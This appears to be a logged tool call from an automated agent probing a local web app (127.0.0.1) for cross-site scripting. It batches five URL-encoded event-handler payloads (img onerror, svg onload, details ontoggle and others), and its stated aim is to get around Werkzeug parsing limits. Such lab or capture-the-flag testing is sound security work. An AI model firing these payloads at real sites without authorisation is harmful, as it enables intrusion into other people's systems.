# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 测试URL编码后的事件处理器payload绕过Werkzeug解析限制","directly_call_identifier":"page_name_encoded_event_xss","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32787","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"XSS","max-body-size":4096,"method":"GET","paths":"/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%3E\n/page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E\n/page?name=%3Cinput%20onfocus%3Dalert(%27XSS%27)%20autofocus%3E\n/page?name=%3Cdetails%20open%20ontoggle%3Dalert(%27XSS%27)%3E\n/page?name=%3Cbody%20onload%3Dalert(%27XSS%27)%3E","redirect-times":3,"timeout":10}}
```

